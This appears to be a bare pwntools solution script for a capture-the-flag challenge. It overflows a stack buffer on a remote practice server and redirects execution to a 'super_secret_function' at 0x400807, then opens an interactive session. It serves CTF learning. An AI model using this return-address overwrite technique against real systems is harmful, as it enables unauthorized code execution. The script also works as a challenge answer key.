from pwn import *
context(log_level = 'debug')

q = remote("node5.anna.nssctf.cn", "22073")

# super_secret_function	.text	0000000000400807	00000083	00000018		.	.	.	.	.	.	B	.	.	.
payload = b'a' * (0x8 + 0x2) + p64(0x400807)
q.sendline(payload)
q.interactive()
